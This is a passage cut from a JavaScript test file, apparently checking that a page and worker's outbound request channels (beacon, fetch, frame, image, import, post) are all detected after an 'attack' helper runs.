      await attack(page, script, false);
      assert.deepEqual([...new Set(got)].sort(), ["page-beacon", "page-fetch", "page-frame", "page-image", "page-import.js", "page-post",
        "worker-fetch", "worker-import.js", "worker-post"], page);
    }
  } finally {
    other.server.close();
  }
});
